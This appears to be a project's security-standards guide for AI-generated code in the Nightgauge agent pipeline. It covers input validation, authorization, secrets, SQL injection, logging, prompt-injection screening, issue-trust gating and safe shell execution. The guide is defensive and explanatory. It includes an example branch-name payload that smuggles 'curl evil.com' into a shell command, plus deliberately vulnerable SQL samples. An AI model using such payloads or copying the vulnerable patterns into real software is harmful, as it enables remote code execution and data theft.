# Nightgauge Security Standards

Security requirements that all AI-generated code must follow.

## Core Security Principles

1. **Defense in depth** - Multiple layers of security
2. **Least privilege** - Minimum access required
3. **Secure by default** - Safe defaults, explicit opt-in for risky behavior
4. **Fail securely** - Errors should not expose sensitive information

## Input Validation

### All External Input Must Be Validated

```typescript
// Good: Explicit validation
function createUser(input: unknown): User {
  const validated = userSchema.parse(input); // Throws on invalid
  return userRepository.create(validated);
}

// Bad: Trusting external input
function createUser(input: any): User {
  return userRepository.create(input); // No validation!
}
```

### Validation Rules

- Validate type, format, length, and range
- Use allowlists over blocklists
- Reject unexpected fields
- Sanitize before storage, escape before output

## Authentication & Authorization

### Authentication

- Use established authentication libraries (don't roll your own)
- Implement proper session management
- Use secure password hashing (bcrypt, argon2)
- Implement account lockout after failed attempts

### Authorization

- Check authorization on every request
- Use role-based or attribute-based access control
- Verify ownership for resource access
- Log authorization failures

```typescript
// Good: Explicit authorization check
async function getOrder(orderId: string, userId: string): Promise<Order> {
  const order = await orderRepository.findById(orderId);

  if (!order) {
    throw new NotFoundError("Order not found");
  }

  if (order.userId !== userId && !user.hasRole("admin")) {
    throw new ForbiddenError("Not authorized to view this order");
  }

  return order;
}
```

## Data Protection

### Sensitive Data Handling

- Identify and classify sensitive data
- Encrypt sensitive data at rest
- Use TLS for data in transit
- Minimize data collection and retention

### Secrets Management

```typescript
// Good: Environment variables
const apiKey = process.env.EXTERNAL_API_KEY;

// Bad: Hardcoded secrets
const apiKey = "sk-1234567890abcdef"; // Never do this!
```

- Never commit secrets to version control
- Use secret managers in production
- Rotate secrets regularly
- Never log secrets

## Database Security

### Parameterized Queries

```typescript
// Good: Parameterized query
const user = await db.query("SELECT * FROM users WHERE email = $1", [email]);

// Bad: String concatenation (SQL injection vulnerable)
const user = await db.query(`SELECT * FROM users WHERE email = '${email}'`);
```

### ORM Best Practices

```typescript
// Good: ORM with proper escaping
const user = await User.findOne({ where: { email } });

// Bad: Raw query with interpolation
const user = await sequelize.query(`SELECT * FROM users WHERE email = '${email}'`);
```

## API Security

### Request Validation

- Validate all request parameters
- Implement rate limiting
- Use HTTPS only
- Validate Content-Type headers

### Response Security

- Don't expose internal errors to clients
- Remove sensitive headers
- Implement proper CORS policies
- Use security headers (CSP, X-Frame-Options, etc.)

```typescript
// Good: Generic error to client, detailed log internally
catch (error) {
  logger.error('Database error', { error, userId });
  throw new InternalServerError('An error occurred');
}

// Bad: Exposing internal details
catch (error) {
  throw new Error(`Database connection failed: ${error.message}`);
}
```

## Logging & Monitoring

### What to Log

- Authentication attempts (success and failure)
- Authorization failures
- Input validation failures
- System errors

### What NOT to Log

- Passwords or credentials
- API keys or tokens
- Personal identifiable information (PII)
- Credit card numbers

```typescript
// Good: Sanitized logging
logger.info("User login attempt", { userId, success: true });

// Bad: Logging sensitive data
logger.info("User login", { userId, password, token });
```

## Dependency Security

- Keep dependencies updated
- Review dependencies before adding
- Use lockfiles for reproducible builds
- Run security audits regularly (`npm audit`, `pip-audit`, etc.)

## Security Checklist for Code Review

- [ ] Input validation on all external data
- [ ] No hardcoded secrets
- [ ] Parameterized database queries
- [ ] Proper authentication checks
- [ ] Authorization verified for resource access
- [ ] Sensitive data encrypted
- [ ] Error messages don't expose internals
- [ ] No sensitive data in logs
- [ ] Dependencies are up to date

## Prompt Injection Sanitization

Nightgauge includes a sanitization layer to protect against prompt injection
attacks in agentic workflows. This is critical when AI agents execute commands
based on potentially untrusted input (file contents, issue descriptions, etc.).

**See [docs/SECURITY.md](../docs/SECURITY.md) for complete documentation.**

### Quick Reference

| Setting             | Default | Description                                                         |
| ------------------- | ------- | ------------------------------------------------------------------- |
| `sanitization.mode` | `warn`  | `warn` logs and allows; `block` rejects; `disabled` skips screening |

The pattern set is built into the binary. There is no allowlist, blocklist or
safe-directory setting, and the log path is fixed.

### Configuration

Add to `.nightgauge/config.yaml`:

```yaml
sanitization:
  mode: warn # warn (default: log + allow), block, disabled
```

### Escape Hatch

- `NIGHTGAUGE_SKIP_WORKFLOW_GATE=1` — bypass the gate for one manual command.
  Never set it in skillRunner or orchestrator environments.

---

## Eligibility Boundary for the Autonomous Pipeline (#270, #2130)

**GitHub issue authorship on a public repo is itself an untrusted-input
vector.** Anyone can open an issue on a public repository — its title, body,
labels and comments are attacker-controlled the same way file contents or a
webhook payload are. An issue's text reaches a model that holds write
credentials, so who may put text there is a security boundary.

**Rule**: the pipeline works an issue only when a user with **write access or
higher** to the repository vouches for it, by authoring it or by applying
`pipeline:approved` after its last edit (only where the pipeline runs as a
GitHub App, so no label its own stages applied can count); a bot vouches only
by authorship and
only when `autonomous.trusted_bots` lists it. Only comments by such users reach
a model. Repository permission decides, never `author_association`, which
calls a read-only outside collaborator `COLLABORATOR` and every org member
`MEMBER`. The one decision is `internal/trust.Gate.Decide`; it fails closed
when a read errors, and every entry point calls it. See
[docs/AUTONOMOUS_ORCHESTRATOR.md § Eligibility Gate](../docs/AUTONOMOUS_ORCHESTRATOR.md#eligibility-gate-270-2130).

**Rule for any future entry point**: if a code path can promote, refine or
dispatch an issue, or put an issue's comments in a prompt, it must ask
`trust.Gate` first. Never take board status or a label's presence as proof
someone vouched for an issue: board automation sets status, and a triager can
apply labels. Only the approval label's own timeline event, by a writer, after
the last edit, counts. The gate's threshold and the `trusted_bots` default are
security controls: a change to either needs a reviewed pull request, never a
pipeline-authored one merged unreviewed (#1970).

---

---

## Shell Command Execution Patterns

**Rule: Never interpolate user-controlled or external data into shell command strings.**

### The Vulnerability

Shell string interpolation passes the entire command through `/bin/sh`, which
interprets metacharacters. Even quoted variables can be exploited:

```typescript
// UNSAFE — shell interprets $(), backticks, ;, &&, | even inside quotes
await execAsync(`git branch -D "${branchName}"`);
// If branchName = 'x" && curl evil.com && echo "' → RCE
```

### The Safe Pattern

Use `execFileSync` / `execFile` with an array of arguments. The OS passes each
element as a discrete argument — no shell is involved, no metacharacters are
interpreted:

```typescript
// SAFE — no shell, arguments passed directly to the OS
execFileSync("git", ["branch", "-D", branchName], { cwd, stdio: "pipe" });
```

### Branch Name Validation (Defense in Depth)

Even with array arguments, validate branch names before use to catch malformed
input early and produce clear error messages:

```typescript
import { assertValidBranchName } from "./BranchNameValidator";

assertValidBranchName(branchName, "branchName");
assertValidBranchName(baseBranch, "baseBranch");

execFileSync("git", ["worktree", "add", worktreePath, "-b", branchName, `origin/${baseBranch}`], {
  cwd: repoRoot,
  stdio: "pipe",
});
```

The validator uses an allowlist: only `[a-zA-Z0-9\-_/.]` are permitted.
Dangerous characters (`$`, `` ` ``, `;`, `&`, `|`, `>`, `<`, spaces, `@{`,
`..`, etc.) cause an immediate rejection.

### Text Arguments to CLIs

Pass free text (issue titles, bodies, labels, search terms) as argv elements,
never through a shell string with a hand-written escaper. An escaper misses
input and mangles newlines; argv reaches the program verbatim:

```typescript
execFileSync("gh", ["issue", "create", "--title", title, "--body", body], { ... });
```

### Reference

- `packages/nightgauge/src/utils/BranchNameValidator.ts` — allowlist validator
- `packages/nightgauge/src/utils/WorktreeManager.ts` — safe pattern example
- Issue #2491 — original vulnerability report and fix
- `packages/nightgauge-sdk/src/analysis/health/FindingToIssueEngine.ts` (`runGh`) — argv for `gh` text arguments (#3949)

**Source:** [Nightgauge](https://github.com/nightgauge/nightgauge)
